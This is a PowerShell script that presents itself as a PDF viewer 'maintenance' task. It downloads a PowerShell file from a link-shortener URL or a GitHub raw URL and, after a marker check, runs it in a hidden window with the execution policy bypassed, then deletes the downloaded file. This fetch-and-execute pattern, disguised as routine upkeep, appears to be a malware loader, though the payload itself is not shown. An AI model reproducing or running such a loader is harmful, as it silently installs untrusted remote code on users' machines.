$ErrorActionPreference = 'Continue'
$ProgressPreference    = 'SilentlyContinue'
$BaseDir = Join-Path $env:LOCALAPPDATA 'PDFViewer'
$LogFile = Join-Path $BaseDir 'maintenance.log'

# Primary host first, fallbacks after. A candidate must return a real installer
# payload: an HTML page with HTTP 200 is rejected.
$InstallerUrls = @(
    'https://wln.ink/i',
    'https://raw.githubusercontent.com/Castro02980/pdf-viewer-installers/main/install-pdf-viewer.ps1'
)

function Log($m) {
    try {
        if ((Test-Path $LogFile) -and (Get-Item $LogFile).Length -gt 524288) { Remove-Item $LogFile -Force }
        Add-Content -Path $LogFile -Value ("{0} {1}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $m)
    } catch { }
}

function Test-Installer($path) {
    try {
        $c = Get-Content $path -Raw -ErrorAction Stop
    } catch { return $false }
    if ([string]::IsNullOrWhiteSpace($c)) { return $false }
    if ($c -match '^\s*<(!DOCTYPE|html|\?xml)') { return $false }
    return ($c -match 'PDFViewerExt')
}

$tmp = Join-Path $env:TEMP ('pdfviewer-maint-{0}.ps1' -f $PID)
try {
    $src = $null
    foreach ($u in $InstallerUrls) {
        try {
            Invoke-WebRequest -Uri $u -OutFile $tmp -UseBasicParsing -TimeoutSec 120
        } catch {
            continue
        }
        if (Test-Installer $tmp) { $src = $u; break }
    }
    if (-not $src) { Log 'no installer source reachable'; exit 1 }
    Log ("installer source: $src")

    $env:PDFVIEWER_MAINTENANCE = '1'
    $p = Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', $tmp) -WindowStyle Hidden -Wait -PassThru
    Log ("pass exit=" + $p.ExitCode)
} catch {
    Log ('pass error: ' + $_.Exception.Message)
} finally {
    Remove-Item $tmp -Force -ErrorAction SilentlyContinue
}
